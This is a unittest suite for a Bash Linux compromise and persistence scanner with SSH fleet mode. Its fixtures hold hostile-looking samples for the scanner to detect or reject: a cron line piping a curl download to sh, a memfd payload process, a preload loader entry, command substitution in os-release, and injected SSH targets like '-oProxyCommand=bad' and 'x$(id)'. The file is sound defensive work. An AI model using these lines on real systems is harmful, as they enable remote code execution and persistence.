"""Offline fixtures: never inspect or alter the host's persistence configuration."""
import os
from pathlib import Path
import shutil
import subprocess
import tempfile
import unittest


SCRIPT = Path(__file__).resolve().parents[1] / "combotux.sh"
BASH = os.environ.get("COMBOTUX_TEST_BASH", shutil.which("bash"))


class ScannerTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.proc = self.root / "proc"
        self.proc.mkdir()
        self.now = 1800000000

    def file(self, path, text="", executable=False):
        target = self.root / path.lstrip("/")
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text)
        if executable:
            target.chmod(0o755)
        return target

    def run_scan(self, body, prelude=""):
        # Source exposes functions only; it does not run main or modify the host.
        setup = r'''
source "$COMBOTUX_SCRIPT"
ROOT=$(cd "$FIXTURE_ROOT" && pwd -P)
PROC=$ROOT/proc
NOW=1800000000
SELF=/combotux.sh
PKG=none
# GNU stat shim allows the same deterministic fixtures on macOS and Linux.
stat() {
    local format= path=
    while [ "$#" -gt 0 ]; do
        case $1 in -L|--) shift ;; -c) format=$2; shift 2 ;; *) path=$1; shift ;; esac
    done
    case $format in
        %W) printf '%s\n' "${TEST_BIRTH:-0}" ;;
        %Y|%Z) printf '%s\n' "${TEST_CHANGED:-1799999900}" ;;
        %s) printf '100\n' ;;
    esac
}
'''
        env = dict(os.environ, COMBOTUX_SCRIPT=str(SCRIPT), FIXTURE_ROOT=str(self.root), LC_ALL="C")
        result = subprocess.run([BASH, "-c", setup + prelude + "\n" + body],
                                env=env, text=True, capture_output=True)
        self.assertEqual(result.returncode, 0, result.stderr + result.stdout)
        self.assertEqual(result.stderr, "", result.stderr)
        return result.stdout

    def process(self, pid, comm, exe=None, args=None, flags=0, state="S"):
        directory = self.proc / str(pid)
        directory.mkdir()
        (directory / "comm").write_text(comm + "\n")
        (directory / "status").write_text(f"State:\t{state} (state)\nUid:\t1000\t1000\t1000\t1000\n")
        (directory / "stat").write_text(f"{pid} ({comm}) {state} 1 1 1 0 0 {flags} 0\n")
        (directory / "cmdline").write_bytes(b"" if args is None else b"\0".join(x.encode() for x in args) + b"\0")
        if exe is not None:
            (directory / "exe").symlink_to(exe)

    def test_kernel_disguise_requires_userspace_executable(self):
        self.process(100, "[kworker]", "/tmp/.cache/deadbeef01234567", ["[kworker]"])
        self.process(101, "kworker/0:1", flags=2097152)
        out = self.run_scan('scan_processes; printf "gaps=%s\\n" "$GAPS"')
        for rule in ("PROC_KERNEL_DISGUISE", "PROC_WRITABLE_PATH", "PROC_HIDDEN_PATH", "PROC_HASH_NAME"):
            self.assertIn(rule, out)
        self.assertIn("uid=1000", out)
        self.assertIn("gaps=0", out)
        self.assertNotIn("pid=101", out)

    def test_empty_cmdline_is_not_assumed_kernel_thread(self):
        self.process(100, "hidden")
        out = self.run_scan('scan_processes; printf "gaps=%s\\n" "$GAPS"')
        self.assertIn("gaps=1", out)

    def test_zombie_not_reported_as_visibility_gap(self):
        self.process(100, "zombie", state="Z")
        out = self.run_scan('scan_processes; printf "gaps=%s\\n" "$GAPS"')
        self.assertIn("gaps=0", out)

    def test_deleted_memfd_and_script_arguments(self):
        self.process(100, "worker", "/memfd:payload (deleted)", ["python3", "/dev/shm/job.py", "/combotux.sh", "secret-token"])
        out = self.run_scan("scan_processes")
        for rule in ("PROC_DELETED_EXE", "PROC_MEMFD", "PROC_TEMP_ARGUMENT"):
            self.assertIn(rule, out)
        self.assertNotIn("secret-token", out)
        self.assertNotIn("path argument=/combotux.sh", out)

    def test_recent_fallback_not_called_creation_time(self):
        out = self.run_scan('recent /file; printf "%s\\n" "$RECENCY"')
        self.assertIn("creation time unavailable", out)
        self.assertIn("mtime=", out)

    def test_birth_time_and_old_file(self):
        out = self.run_scan('TEST_BIRTH=1799999999; recent /file; printf "%s\\n" "$RECENCY"; '
                            'TEST_BIRTH=1700000000; if recent /file; then echo WRONG; fi')
        self.assertIn("birth=1799999999", out)
        self.assertNotIn("WRONG", out)

    def test_dpkg_owned_unowned_error_and_glob(self):
        prelude = r'''
PKG=dpkg
dpkg-query() {
    case $3 in
        /owned) echo 'base: /owned'; return 0 ;;
        /missing) echo 'dpkg-query: no path found matching pattern /missing'; return 1 ;;
        *) echo 'database unreadable'; return 2 ;;
    esac
}
'''
        out = self.run_scan('for p in /owned /missing /broken "/wild*"; do ownership "$p"; echo "$OWNER_STATUS"; done', prelude)
        self.assertEqual(out.splitlines(), ["owned", "unowned", "unknown", "unknown"])

    def test_rpm_error_is_not_unowned(self):
        out = self.run_scan('ownership /x; echo "$OWNER_STATUS"',
                            'PKG=rpm\nrpm() { echo "rpmdb damaged"; return 1; }')
        self.assertEqual(out.strip(), "unknown")

    def test_rpm_unowned(self):
        out = self.run_scan('ownership /x; echo "$OWNER_STATUS"',
                            'PKG=rpm\nrpm() { echo "file /x is not owned by any package"; return 1; }')
        self.assertEqual(out.strip(), "unowned")

    def test_merged_usr_ownership(self):
        self.file("/usr/bin/tool")
        (self.root / "bin").symlink_to(self.root / "usr/bin")
        prelude = r'''
PKG=dpkg
dpkg-query() {
    case $3 in /bin/tool) echo 'pkg: /bin/tool'; return 0 ;; esac
    echo 'dpkg-query: no path found matching pattern'; return 1
}
'''
        out = self.run_scan('ownership /usr/bin/tool; echo "$OWNER_STATUS"', prelude)
        self.assertEqual(out.strip(), "owned")

    def test_systemd_timer_dropin_and_mask(self):
        self.file("/etc/systemd/system/odd.timer", "[Timer]\nOnBootSec=1m\n")
        self.file("/etc/systemd/system/odd.service.d/override.conf", "[Service]\nExecStart=/dev/shm/worker\n")
        (self.root / "etc/systemd/system/masked.service").symlink_to("/dev/null")
        out = self.run_scan("scan_units", 'ownership() { OWNER_STATUS=unowned; }')
        self.assertIn("UNIT_TIMER", out)
        self.assertIn("override.conf", out)
        self.assertIn("PERSIST_CONTENT", out)
        self.assertNotIn("UNIT_LINK_PATH", out)

    def test_user_unit_in_nonstandard_home(self):
        self.file("/etc/passwd", "alice:x:1000:1000::/srv/alice:/bin/bash\n")
        self.file("/srv/alice/.config/systemd/user/watch.timer", "[Timer]\nOnCalendar=daily\n")
        out = self.run_scan("scan_units")
        self.assertIn("/srv/alice/.config/systemd/user/watch.timer", out)

    def test_relative_unit_link_to_temporary_location(self):
        self.file("/tmp/evil.service", "[Service]\nExecStart=/bin/true\n")
        directory = self.root / "etc/systemd/system"
        directory.mkdir(parents=True)
        (directory / "odd.service").symlink_to("../../../tmp/evil.service")
        out = self.run_scan("scan_units")
        self.assertIn("UNIT_LINK_PATH", out)
        self.assertIn("resolved=/tmp/evil.service", out)

    def test_cron_loader_and_no_execution(self):
        self.file("/etc/cron.d/job", "* * * * * root curl https://example.invalid/x | sh\n# /tmp/comment\n")
        self.file("/etc/ld.so.preload", "/usr/local/lib/monitor.so\n")
        sentinel = self.root / "must-not-exist"
        self.file("/etc/profile.d/no-execute.sh", f"touch '{sentinel}'\n", executable=True)
        out = self.run_scan("scan_persistence")
        self.assertIn("download piped to shell", out)
        self.assertIn("LOADER_PRELOAD", out)
        self.assertNotIn("temporary-path reference", out)
        self.assertFalse(sentinel.exists())

    def test_unowned_binaries_and_local_context(self):
        self.file("/usr/bin/odd name", "binary", executable=True)
        self.file("/usr/bin/data", "not executable")
        self.file("/usr/local/bin/local", "local", executable=True)
        out = self.run_scan("scan_binaries", 'ownership() { OWNER_STATUS=unowned; }')
        self.assertIn("BIN_UNOWNED:", out)
        self.assertIn("BIN_LOCAL_UNOWNED", out)
        self.assertIn("Executable files inspected: 2", out)
        self.assertNotIn("/usr/bin/data", out)

    def test_deep_finds_lib_executable(self):
        self.file("/usr/lib/hidden/tool", executable=True)
        out = self.run_scan("DEEP=1; scan_binaries", 'ownership() { OWNER_STATUS=unowned; }')
        self.assertIn("/usr/lib/hidden/tool", out)

    def test_escape_sequences_and_newlines_are_sanitized(self):
        out = self.run_scan("finding HIGH TEST $'bad\\033[2J\\n[OK]\\rname'")
        self.assertNotIn("\x1b", out)
        self.assertEqual(len(out.splitlines()), 1)
        self.assertIn("bad?[2J?[OK]?name", out)

    def test_traversal_failure_counted(self):
        self.file("/usr/bin/file", executable=True)
        out = self.run_scan('scan_binaries; echo "gaps=$GAPS"', 'find() { return 1; }')
        self.assertIn("gaps=1", out)

    def test_os_release_is_data(self):
        sentinel = self.root / "must-not-exist"
        self.file("/etc/os-release", f'ID=debian\nVERSION_ID="13"\nPRETTY_NAME="$(touch {sentinel})"\n')
        out = self.run_scan("detect_os", 'dpkg-query() { return 0; }')
        self.assertIn(f"$(touch {sentinel})", out)
        self.assertIn("backend: dpkg", out)
        self.assertFalse(sentinel.exists())

    def test_scanning_keeps_fixture_content_and_metadata(self):
        self.file("/etc/cron.d/job", "* * * * * root /tmp/check\n")
        self.file("/usr/bin/tool", "payload", executable=True)
        def snapshot():
            return {str(p): (p.read_bytes(), p.stat().st_mode, p.stat().st_mtime_ns)
                    for p in self.root.rglob("*") if p.is_file()}
        before = snapshot()
        self.run_scan("scan_persistence; scan_binaries")
        self.assertEqual(before, snapshot())

    def test_main_summary_exit_codes_and_forced_color(self):
        (self.proc / "1").mkdir()
        prelude = r'''
uname() { echo Linux; }
detect_os() { GAPS=0; }
scan_processes() { :; }
scan_units() { :; }
scan_persistence() { :; }
scan_binaries() { :; }
'''
        out = self.run_scan('main --no-color; echo "status=$?"', prelude)
        self.assertIn("status=0", out)
        self.assertNotIn("\x1b", out)
        out = self.run_scan('scan_binaries() { finding HIGH TEST fixture; }; '
                            'main --color always; echo "status=$?"', prelude)
        self.assertIn("status=1", out)
        self.assertIn("\x1b[31m", out)
        out = self.run_scan('scan_binaries() { finding REVIEW TEST fixture; gap fixture; }; '
                            'main --no-color; echo "status=$?"', prelude)
        self.assertIn("status=2", out)

    def test_el6_release_fallback(self):
        self.file("/etc/redhat-release", "CentOS release 6.10 (Final)\n")
        out = self.run_scan("detect_os", 'rpm() { return 0; }')
        self.assertIn("CentOS release 6.10", out)
        self.assertIn("backend: rpm", out)

    def test_package_db_failure_disables_ownership(self):
        self.file("/etc/os-release", "ID=debian\nVERSION_ID=13\n")
        out = self.run_scan('detect_os; ownership /x; echo "$OWNER_STATUS"', 'dpkg-query() { return 2; }')
        self.assertIn("Package database unavailable", out)
        self.assertTrue(out.endswith("unknown\n"))

    def test_cli_help_version_and_usage_errors(self):
        for args, code in ((["--help"], 0), (["--version"], 0), (["--days", "0"], 64),
                           (["--days", "99999999999999999"], 64), (["--days", "01"], 64),
                           (["--days"], 64), (["--color", "bad"], 64), (["--bad"], 64),
                           (["-h"], 64), (["--host", ""], 64), (["--fleet"], 64),
                           (["--sudo"], 64), (["-h", "one", "-f", "hosts"], 64)):
            result = subprocess.run([BASH, str(SCRIPT), *args], capture_output=True)
            self.assertEqual(result.returncode, code, (args, result.stderr))

    def test_single_host_streams_exact_script_and_options(self):
        out = self.run_scan('main -h root@server.example --days 14 --deep --no-color; echo "status=$?"', r'''
ssh() {
    printf 'arg=<%s>\n' "$@"
    cat > "$ROOT/payload"
    return 21
}
''')
        self.assertIn("arg=<root@server.example>", out)
        self.assertIn("arg=<bash -c ", out)
        self.assertIn("combotux --days 14 --color never --deep>", out)
        for option in ("BatchMode=yes", "StrictHostKeyChecking=yes", "ConnectTimeout=10", "-T"):
            self.assertIn(f"arg=<{option}>", out)
        self.assertIn("server.example: findings present (scan exit=1)", out)
        self.assertIn("status=1", out)
        self.assertEqual((self.root / "payload").read_bytes(), SCRIPT.read_bytes())

    def test_fleet_parsing_continues_after_failures(self):
        self.file("hosts", "# comment\r\n\n  clean.example \r\nfindings.example\nincomplete.example\nfail.example\nlast.example")
        out = self.run_scan('main --fleet "$ROOT/hosts" --no-color; echo "status=$?"', r'''
ssh() {
    cat > /dev/null
    while [ "$1" != -- ]; do shift; done
    shift
    case $1 in
        clean.example|last.example) return 20 ;;
        findings.example) return 21 ;;
        incomplete.example) return 22 ;;
        fail.example) return 255 ;;
        *) echo "BAD POSITION: $*"; return 99 ;;
    esac
}
''')
        self.assertIn("Hosts: 5; without findings=2 findings=1 incomplete=1 failed=1", out)
        self.assertIn("last.example: completed without findings", out)
        self.assertIn("fail.example: SSH connection/authentication failure", out)
        self.assertIn("status=2", out)

    def test_fleet_validated_before_any_ssh(self):
        self.file("hosts", "valid.example\nbad;touch-something\n")
        out = self.run_scan('main -f "$ROOT/hosts" 2>/dev/null; echo "status=$?"',
                            'ssh() { echo MUST_NOT_CONNECT; }')
        self.assertIn("status=64", out)
        self.assertNotIn("MUST_NOT_CONNECT", out)

    def test_invalid_targets_are_rejected(self):
        out = self.run_scan(r'''
for host in '-oProxyCommand=bad' 'x;id' 'x$(id)' 'x/y' 'a@b@c' '@host' 'user@-host' 'a b' ''; do
    if valid_target "$host"; then echo "WRONGLY ACCEPTED: $host"; fi
done
for host in example.org root@example.org ssh-alias 192.0.2.1 ::1 root@2001:db8::1; do
    valid_target "$host" || echo "WRONGLY REJECTED: $host"
done
''')
        self.assertEqual(out, "")

    def test_empty_and_missing_fleet_file(self):
        self.file("hosts", "# only comments\n \n")
        out = self.run_scan('main -f "$ROOT/hosts" 2>/dev/null; echo "empty=$?"; '
                            'main -f "$ROOT/missing" 2>/dev/null; echo "missing=$?"',
                            'ssh() { echo MUST_NOT_CONNECT; }')
        self.assertIn("empty=64", out)
        self.assertIn("missing=64", out)
        self.assertNotIn("MUST_NOT_CONNECT", out)

    def test_remote_sudo_and_forced_color(self):
        out = self.run_scan('main --host admin@server --sudo --color always; echo "status=$?"', r'''
ssh() { printf 'arg=<%s>\n' "$@"; cat > /dev/null; return 20; }
''')
        self.assertIn("arg=<sudo -n bash -c ", out)
        self.assertIn("combotux --days 7 --color always>", out)
        self.assertIn("status=0", out)

    def test_remote_command_failure_is_incomplete_overall(self):
        out = self.run_scan('main -h server --no-color; echo "status=$?"',
                            'ssh() { cat > /dev/null; return 127; }')
        self.assertIn("remote command or transport failure (transport exit=127)", out)
        self.assertIn("status=2", out)

    def test_remote_incomplete_scan_status(self):
        out = self.run_scan('main -h server --no-color; echo "status=$?"',
                            'ssh() { cat > /dev/null; return 22; }')
        self.assertIn("server: incomplete scan (scan exit=2)", out)
        self.assertIn("status=2", out)

    def test_streamed_script_entrypoint_runs(self):
        # Plain bash -s remains usable in addition to the SSH wrapper.
        result = subprocess.run([BASH, "-s", "--", "--version"], input=SCRIPT.read_bytes(), capture_output=True)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(b"Combotux 0.2.0", result.stdout)

    def test_mock_ssh_executes_streamed_payload(self):
        out = self.run_scan('main -h server --no-color; echo "status=$?"', r'''
ssh() {
    while [ "$1" != -- ]; do shift; done
    shift 2
    "$BASH" -c "$1 --version"
}
''')
        self.assertIn("Combotux 0.2.0", out)
        self.assertIn("status=0", out)

    def test_sudo_failure_not_misclassified_as_findings(self):
        out = self.run_scan('main -h admin@server --sudo --no-color; echo "status=$?"',
                            'ssh() { cat > /dev/null; return 1; }')
        self.assertIn("remote command or transport failure (transport exit=1)", out)
        self.assertNotIn("findings present", out)
        self.assertIn("status=2", out)

    def test_real_remote_wrapper_preserves_scanner_results(self):
        # Replace main only inside the mock's stdin stream, then execute the
        # real remote shell command. No Linux scan or SSH connection is made.
        for code in (0, 1, 2):
            prelude = r'''
ssh() {
    while [ "$1" != -- ]; do shift; done
    shift 2
    { cat; printf '\nmain() { return %s; }\n' "$TEST_SCAN_STATUS"; } | "$BASH" -c "$1"
}
'''
            out = self.run_scan(f'TEST_SCAN_STATUS={code}; main -h server --no-color; echo "status=$?"', prelude)
            self.assertIn(f"scan exit={code}", out)
            self.assertIn(f"status={code}", out)


if __name__ == "__main__":
    unittest.main()
